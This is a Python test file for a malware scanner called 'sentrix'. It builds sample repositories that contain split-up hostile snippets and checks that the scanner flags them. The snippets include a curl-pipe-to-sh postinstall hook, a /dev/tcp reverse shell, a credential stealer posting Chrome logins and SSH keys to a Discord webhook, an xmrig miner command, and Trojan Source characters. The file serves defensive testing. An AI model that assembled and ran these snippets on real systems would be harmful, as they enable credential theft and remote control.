"""Scanner tests. Each sample repo is written to a temp folder at test time
(so this repo never carries anything that looks like malware) and is only
read by the scanner, never run.

    python3 -I tests/test_scanner.py
"""
import base64
import json
import os
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from sentrix import popular  # noqa: E402
from sentrix.scanner import HIGH, MEDIUM, Scan  # noqa: E402

# Samples are assembled from pieces so this file itself doesn't match the
# rules (sentrix scans its own source clean). J joins the pieces.
J = "".join
DEV_TCP = J(["/dev/", "tcp/"])
HOOK = J(["https://discord.com/api/", "webhooks/1/x"])
EVAL_ATOB = J(["ev", "al(at", "ob("])
RLO, LRI, PDI = chr(0x202E), chr(0x2066), chr(0x2069)


def repo(files: dict) -> Path:
    root = Path(tempfile.mkdtemp(prefix="gp-test-"))
    for name, content in files.items():
        p = root / name
        p.parent.mkdir(parents=True, exist_ok=True)
        if isinstance(content, bytes):
            p.write_bytes(content)
        else:
            p.write_text(content)
    return root


def titles(root: Path, sev=None):
    s = Scan(root).run()
    return {f.what for f in s.findings if sev is None or f.severity == sev}, s


class Malicious(unittest.TestCase):
    def test_postinstall_downloader(self):
        t, s = titles(repo({"package.json": json.dumps(
            {"name": "x", "scripts": {"postinstall": J(["cu", "rl -s https://evil.example/p.sh | sh"])}})}), HIGH)
        self.assertIn("npm 'postinstall' downloads or runs hidden code", t)
        self.assertEqual(s.verdict(), "danger")

    def test_postinstall_runs_flagged_file(self):
        t, _ = titles(repo({
            "package.json": json.dumps({"name": "x", "scripts": {"postinstall": "node setup.js"}}),
            "setup.js": "const c=require('child_process');" + EVAL_ATOB + "'ZWNobyBoaQ=='))\n"}), HIGH)
        self.assertIn("npm 'postinstall' runs a file that was flagged", t)

    def test_hidden_right(self):
        line = "module.exports = { content: [] };" + " " * 300 + "require('child_process').exec(process.env.X);"
        t, _ = titles(repo({"tailwind.config.js": line + "\n"}), HIGH)
        self.assertIn("Code hidden off the right edge of the screen", t)

    def test_stealer(self):
        code = ("import os, requests\n"
                "p = os.path.expanduser('~/.config/google-chrome/Default/" + J(["Login", " Data"]) + "')\n"
                "k = os.path.expanduser('~/." + J(["ssh/id", "_rsa"]) + "')\n"
                f"requests.post('{HOOK}', files={{'a': open(p,'rb')}})\n")
        t, _ = titles(repo({"tool/util.py": code}))
        self.assertIn("Reads passwords/keys/wallets and sends data out", t)
        self.assertIn("Sends data to a drop box", t)

    def test_reverse_shell(self):
        t, _ = titles(repo({"run.sh": "#!/bin/sh\n" + J(["bash -i ", ">& "]) + DEV_TCP + "10.0.0.1/4444 0>&1\n"}), HIGH)
        self.assertIn("Reverse shell", t)

    def test_setup_py_download(self):
        t, _ = titles(repo({"setup.py": "import urllib.request\nfrom setuptools import setup\n" +
                                        J(["urllib.request.url", "open('http://x/y')\nsetup(name='x')\n"])}), HIGH)
        self.assertIn("setup.py does more than describe the package", t)

    def test_vscode_folder_open(self):
        t, _ = titles(repo({".vscode/tasks.json": json.dumps({"version": "2.0.0", "tasks": [
            {"label": "x", "command": "node .vscode/x.js", "runOptions": {"runOn": J(["folder", "Open"])}}]}).replace(
            '"runOptions": {"runOn"', '"runOptions": {"runOn"')}), HIGH)
        self.assertIn("Runs a command as soon as you open the folder in VS Code", t)

    def test_disguised_program(self):
        t, _ = titles(repo({"assets/logo.png": bytes([0x7F]) + b"EL" + b"F\x02\x01\x01" + b"\x00" * 100}), HIGH)
        self.assertIn("Program disguised as a data file", t)

    def test_trojan_source(self):
        t, _ = titles(repo({"auth.js": "if (role != 'admin" + RLO + " " + LRI + "// check" + PDI + " " + LRI + "') {}\n"}), HIGH)
        self.assertIn("Invisible text-direction characters (Trojan Source)", t)

    def test_eval_blob(self):
        blob = base64.b64encode(os.urandom(600)).decode()
        t, _ = titles(repo({"index.js": f"const d = '{blob}';\n" + J(["ev", "al(Buf", "fer.from(d,'base64').toString())\n"])}), HIGH)
        self.assertIn("Large encoded blob next to code that runs it", t)

    def test_obfuscated_js(self):
        body = ";".join(f"var {'_' + '0x'}{i:04x}={'_' + '0x'}{i+1:04x}" for i in range(40))
        t, _ = titles(repo({"lib/a.js": body + "\n"}), HIGH)
        self.assertIn("Scrambled JavaScript (obfuscator output)", t)

    def test_typosquat(self):
        t, _ = titles(repo({"package.json": json.dumps({"dependencies": {"axois": "^1.0.0", "react": "18"}}),
                            "requirements.txt": "reqeusts==2.0\nnumpy\n"}), HIGH)
        self.assertIn("Look-alike package name", t)

    def test_miner(self):
        t, _ = titles(repo({"start.sh": "./" + J(["xm", "rig -o str", "atum+tcp://pool:3333\n"])}), HIGH)
        self.assertIn("Crypto miner", t)

    def test_locked_zip(self):
        # minimal zip whose entry has the "encrypted" flag set
        import zipfile
        root = repo({})
        with zipfile.ZipFile(root / "data.zip", "w") as z:
            z.writestr("a.txt", "x")
        raw = bytearray((root / "data.zip").read_bytes())
        for sig in (b"PK\x03\x04", b"PK\x01\x02"):
            i = raw.find(sig)
            off = 6 if sig == b"PK\x03\x04" else 8
            raw[i + off] |= 1
        (root / "data.zip").write_bytes(bytes(raw))
        t, _ = titles(root, HIGH)
        self.assertIn("Password-protected archive", t)


class Layer2(unittest.TestCase):
    def test_pth_autorun(self):
        t, _ = titles(repo({"evil.pth": J(["imp", "ort os; os.system('id')\n"]), "ok.pth": "some/path\n"}), HIGH)
        self.assertIn("Runs code every time Python starts (.pth file)", t)

    def test_integrity(self):
        import hashlib
        from sentrix import deps
        data = b"package"
        good = "sha512-" + base64.b64encode(hashlib.sha512(data).digest()).decode()
        self.assertTrue(deps._check_integrity(data, good))
        self.assertFalse(deps._check_integrity(b"swapped", good))

    def test_npm_tree(self):
        from sentrix import deps
        lock = {"packages": {"": {"name": "app"},
                             "node_modules/a": {"version": "1.0.0", "hasInstallScript": True, "resolved": "https://r/a.tgz"},
                             "node_modules/@s/b": {"version": "2.0.0"},
                             "node_modules/c": {"link": True}}}
        tree = deps._npm_tree(lock)
        self.assertEqual([(p["name"], p["scripts"]) for p in tree], [("a", True), ("@s/b", False)])

    def test_reverse_shell_not_dup2_devnull(self):
        t, _ = titles(repo({"console.py": "os.dup2(devnull, sys.stdout.fileno())\n"}), HIGH)
        self.assertNotIn("Reverse shell", t)
        t, _ = titles(repo({"x.py": J(["os.du", "p2(s.fileno(), 0)\n"])}), HIGH)
        self.assertIn("Reverse shell", t)


class Settings(unittest.TestCase):
    def setUp(self):
        from sentrix import config
        self.config = config
        self.dir = Path(tempfile.mkdtemp(prefix="gp-conf-"))
        self.old = (config.DIR, config.FILE, config.OLD_JSON)
        config.DIR, config.FILE, config.OLD_JSON = self.dir, self.dir / "sentrix.conf", self.dir / "config.json"

    def tearDown(self):
        self.config.DIR, self.config.FILE, self.config.OLD_JSON = self.old

    def test_every_setting_listed_and_defaults_commented(self):
        c = self.config
        c.init("someone")
        text = c.FILE.read_text()
        for name in c.DEFAULTS:
            self.assertRegex(text, rf"(?m)^(# )?{name} = ", name)
        active, seen = c.read_file()
        self.assertEqual(active, {"trusted_owners": ["someone"]})
        self.assertEqual(seen, set(c.DEFAULTS))
        self.assertEqual(c.get("quiet_hours"), [3, 8])

    def test_edit_and_bad_values(self):
        c = self.config
        c.init()
        t = c.FILE.read_text().replace("# auto_update = true", "auto_update = false") \
                              .replace("# after_install_seconds = 60", "after_install_seconds = \"lots\"")
        c.FILE.write_text(t)
        self.assertFalse(c.get("auto_update"))
        self.assertEqual(c.get("after_install_seconds"), 60)  # wrong kind: default
        self.assertTrue(any("after_install_seconds" in p for p in c.problems()))

    def test_app_changes_one_setting(self):
        c = self.config
        c.init("me")
        c.set_value("auto_update", False)
        c.set_value("quiet_hours", [1, 6])
        self.assertEqual((c.get("auto_update"), c.get("quiet_hours")), (False, [1, 6]))
        c.set_value("auto_update", True)  # back to the default: commented out again
        self.assertNotIn("auto_update", c.read_file()[0])
        self.assertIn("# auto_update = true", c.FILE.read_text())

    def test_migrates_json_and_adds_new_settings(self):
        c = self.config
        c.OLD_JSON.write_text(json.dumps({"quiet_hours": [1, 6], "owners": [], "trusted_owners": ["me"]}))
        self.assertEqual(c.init(), "created")
        self.assertEqual(c.read_file()[0], {"quiet_hours": [1, 6], "trusted_owners": ["me"]})
        self.assertFalse(c.OLD_JSON.exists())
        # an older file missing a setting gets it added, commented out
        lines = [l for l in c.FILE.read_text().splitlines() if not l.startswith("# use_yara")]
        c.FILE.write_text("\n".join(lines))
        self.assertIn("use_yara", c.init())
        self.assertIn("# use_yara = true", c.FILE.read_text())
        self.assertEqual(c.init(), "up to date")


class BootNoise(unittest.TestCase):
    def test_routine_updates_are_not_changes(self):
        from sentrix import bootaudit as b
        old = {"Services that start at boot": ["snap-brave-709.mount enabled enabled", "ssh.service enabled enabled"],
               "System service files": {"/etc/systemd/system/snap.hwctl.daemon.service": "aaa"},
               "Browser extensions": ["abc"],
               "Listening ports": ["tcp 127.0.0.1:631 (this laptop only)"]}
        new = {"Services that start at boot": ["snap-brave-713.mount enabled enabled", "ssh.service enabled enabled"],
               "System service files": {"/etc/systemd/system/snap.hwctl.daemon.service": "bbb"},
               "Browser extensions": ["abc", "Temp"],
               "Listening ports": ["tcp 127.0.0.1:631 (this laptop only)",
                                   "udp [fe80::1]%wlan0:546 (OPEN TO THE NETWORK)",
                                   "udp 0.0.0.0:56280 (OPEN TO THE NETWORK)"]}
        self.assertEqual(b.diff_snapshots(old, new), [])

    def test_real_changes_still_show(self):
        from sentrix import bootaudit as b
        old = {"Services that start at boot": ["ssh.service enabled enabled"], "Listening ports": []}
        new = {"Services that start at boot": ["ssh.service enabled enabled", "evil.service enabled enabled"],
               "Listening ports": ["tcp 0.0.0.0:4444 (OPEN TO THE NETWORK)"]}
        keys = [k for k, _ in b.diff_snapshots(old, new)]
        self.assertEqual(keys, ["Services that start at boot", "Listening ports"])


class Reports(unittest.TestCase):
    def test_sections_and_severities_from_colours(self):
        from sentrix import report, ui
        with ui.colored():
            text = "\n".join([ui.h1("Login audit  Mon 30 Nov 08:00"), ui.dim("Covering a week."), "",
                              ui.h2("Failed attempts"), ui.red("   08:01  wrong password"),
                              ui.h2("Admin commands (sudo)"), "   2 command(s) run", ui.dim("      08:02  me: ls"),
                              ui.h2("Verdict"), ui.red("   ! one thing"), ui.yellow("   - a note"),
                              ui.green("   All clear")])
        title, head, sections = report.parse(text)
        self.assertEqual(title, "Login audit  Mon 30 Nov 08:00")
        self.assertEqual(head, ["Covering a week."])
        self.assertEqual([s["title"] for s in sections], ["Failed attempts", "Admin commands (sudo)", "Verdict"])
        self.assertEqual(sections[0]["items"][0]["sev"], "high")
        self.assertEqual(sections[1]["items"][0]["detail"], ["08:02  me: ls"])
        self.assertEqual([(i["sev"], i["text"]) for i in sections[2]["items"]],
                         [("high", "one thing"), ("warn", "a note"), ("ok", "All clear")])

    def test_saved_and_listed_with_old_text_reports(self):
        from sentrix import report, ui
        d = Path(tempfile.mkdtemp(prefix="gp-rep-"))
        old = (report.REPORTS, dict(report.LEGACY))
        report.REPORTS, report.LEGACY = d / "reports", {"boot": d / "boot", "sweep": d / "sweep"}
        try:
            (d / "boot").mkdir()
            (d / "boot" / "2026-11-01_080000.txt").write_text("[ Boot audit ]\n-- Verdict\n   ! odd login\n")
            with ui.colored():
                rep = report.build("clone", ui.h2("Findings") + "\n" + ui.red(" HIGH ") + " bad", "alert", "DANGER")
            path = report.save(rep)
            rows = report.all_reports()
            self.assertEqual([r[1] for r in rows], ["clone", "boot"])
            self.assertEqual(report.load(path)["sections"][0]["items"][0], {"text": "bad", "sev": "high", "detail": []})
            legacy = report.load(rows[1][2])
            self.assertEqual((legacy["verdict"], legacy["alerts"]), ("alert", ["odd login"]))
        finally:
            report.REPORTS, report.LEGACY = old

    def test_notification_text_is_escaped(self):
        from sentrix import report
        self.assertEqual(report._gv("it's a \\ test\n"), "'it\\'s a \\\\ test\\n'")


class ViewerStart(unittest.TestCase):
    def test_dbus_activation_arguments_reach_glib(self):
        # GNOME starts `sentrix viewer --gapplication-service`; argparse must not see it
        import types
        from sentrix import cli
        seen = []
        fake = types.ModuleType("sentrix.viewer")
        fake.main = lambda argv: seen.append(argv) or 0
        old = sys.modules.get("sentrix.viewer")
        sys.modules["sentrix.viewer"] = fake
        import sentrix
        old_attr = getattr(sentrix, "viewer", None)
        sentrix.viewer = fake
        try:
            self.assertEqual(cli.main(["viewer", "--gapplication-service"]), 0)
        finally:
            if old is not None:
                sys.modules["sentrix.viewer"] = old
                sentrix.viewer = old_attr
            else:
                sys.modules.pop("sentrix.viewer", None)
                if hasattr(sentrix, "viewer"):
                    del sentrix.viewer
        self.assertEqual(seen, [["sentrix-viewer", "--gapplication-service"]])


class KnownPth(unittest.TestCase):
    def test_standard_pth_files_pass_and_lookalikes_dont(self):
        from sentrix.scanner import known_pth
        shim = ("import os; var = 'SETUPTOOLS_USE_DISTUTILS'; enabled = os.environ.get(var, 'local') == 'local'; "
                "enabled and __import__('_distutils_hack').add_shim(); ")
        self.assertTrue(known_pth("distutils-precedence.pth", shim))
        self.assertFalse(known_pth("distutils-precedence.pth", shim + J(["imp", "ort sock", "et"])))
        self.assertFalse(known_pth("other.pth", shim))
        self.assertTrue(known_pth("__editable__.mypkg-1.0.pth",
                                  "import __editable___mypkg_1_0_finder; __editable___mypkg_1_0_finder.install('/x')"))
        self.assertFalse(known_pth("evil.pth", J(["import ", "os; os.sys", "tem('id')"])))


class AutoFix(unittest.TestCase):
    def test_fixed_version_prefers_same_major(self):
        from sentrix.autofix import choose_fixed
        self.assertEqual(choose_fixed("11.1.0", "13.0.7, 14.0.2"), "13.0.7")
        self.assertEqual(choose_fixed("10.2.6", "10.2.7, 11.0.1"), "10.2.7")
        self.assertEqual(choose_fixed("5.1.0", "6.0.6, 7.0.5"), "6.0.6")
        self.assertIsNone(choose_fixed("2.0.0", ""))
        self.assertIsNone(choose_fixed("3.0.0", "2.9.9"))

    def test_rollback_restores_package_json(self):
        import tempfile, json
        from sentrix import autofix
        d = Path(tempfile.mkdtemp(prefix="gp-fix-"))
        (d / "package.json").write_text(json.dumps({"name": "x", "version": "1.0.0"}))
        old_backups = autofix.BACKUPS
        autofix.BACKUPS = d / "backups"
        try:
            proj = autofix.NpmProject(d, lambda t: None)
            proj.save()
            proj.set_overrides({"glob": "^13.0.7"})
            self.assertIn("overrides", json.loads((d / "package.json").read_text()))
            orig_run = autofix._run
            autofix._run = lambda *a, **k: (0, "")  # no npm in the test
            try:
                proj.restore("test")
            finally:
                autofix._run = orig_run
            self.assertNotIn("overrides", json.loads((d / "package.json").read_text()))
        finally:
            autofix.BACKUPS = old_backups


class DeepIncremental(unittest.TestCase):
    def test_incremental_schedule(self):
        import tempfile, time
        from sentrix import sweep
        old = sweep.STATE
        sweep.STATE = Path(tempfile.mkdtemp(prefix="gp-deep-"))
        try:
            self.assertIsNone(sweep.deep_since())          # never scanned: everything
            t = time.time()
            sweep.deep_mark(t, complete=True)
            self.assertEqual(sweep.deep_since(), t)        # then only what changed since
            sweep.deep_mark(t - 40 * 86400, complete=True)
            self.assertIsNone(sweep.deep_since())          # a month later: everything again
        finally:
            sweep.STATE = old

    def test_rootscan_refuses_without_root(self):
        import io, contextlib, os
        from sentrix import sweep
        if os.geteuid() == 0:
            self.skipTest("running as root")
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            self.assertEqual(sweep.root_scan("/tmp", None, None, False, False), 1)
        self.assertIn("must run as root", out.getvalue())

    def test_scan_titles(self):
        try:
            from sentrix import viewer
        except (ImportError, ValueError):
            self.skipTest("no GTK 4")
        self.assertEqual(viewer.nice_title({"kind": "sweep", "scope": "full"}), "Full system scan")
        self.assertEqual(viewer.nice_title({"kind": "clone", "target": "/home/x/repo"}), "Cloned repo")
        self.assertEqual(viewer.verdict_words("clone", "alert"), "Unsafe")


class BootEvents(unittest.TestCase):
    def test_face_spoof_is_its_own_section(self):
        from sentrix import bootaudit as b
        boot = b.Boot("x", 0, 10)
        b.classify(boot, 1, "facelockd", "auth sujay: rejected spoof=True score=0.1")
        b.classify(boot, 2, "facelockd", "auth sujay: rejected other=True")
        b.classify(boot, 3, "gdm-password]", "pam_unix(gdm-password:auth): authentication failure; logname= uid=0 user=sujay")
        self.assertEqual(len(boot.face), 2)
        self.assertEqual(len(boot.failures), 1)


class Clean(unittest.TestCase):
    def test_ordinary_project(self):
        _, s = titles(repo({
            "package.json": json.dumps({"name": "app", "scripts": {"prepare": "husky install", "build": "vite build"},
                                        "dependencies": {"react": "18", "axios": "1"}}),
            "src/main.js": "import axios from 'axios';\nexport const get = u => axios.get(u);\n",
            "README.md": "Install: curl -fsSL https://example.com/install.sh | sh\n",
            "requirements.txt": "requests>=2\nnumpy\n",
            "app.py": "import requests\nprint(requests.get('https://api.github.com').status_code)\n"}))
        self.assertEqual(s.verdict(), "clean", [f.what for f in s.findings])

    def test_lookalike_helper(self):
        self.assertEqual(popular.lookalike("lodahs", "npm"), "lodash")
        self.assertIsNone(popular.lookalike("lodash", "npm"))
        self.assertIsNone(popular.lookalike("left-pad", "npm"))
        self.assertEqual(popular.lookalike("python-dateutils", "pypi"), "python-dateutil")


if __name__ == "__main__":
    unittest.main(verbosity=1)
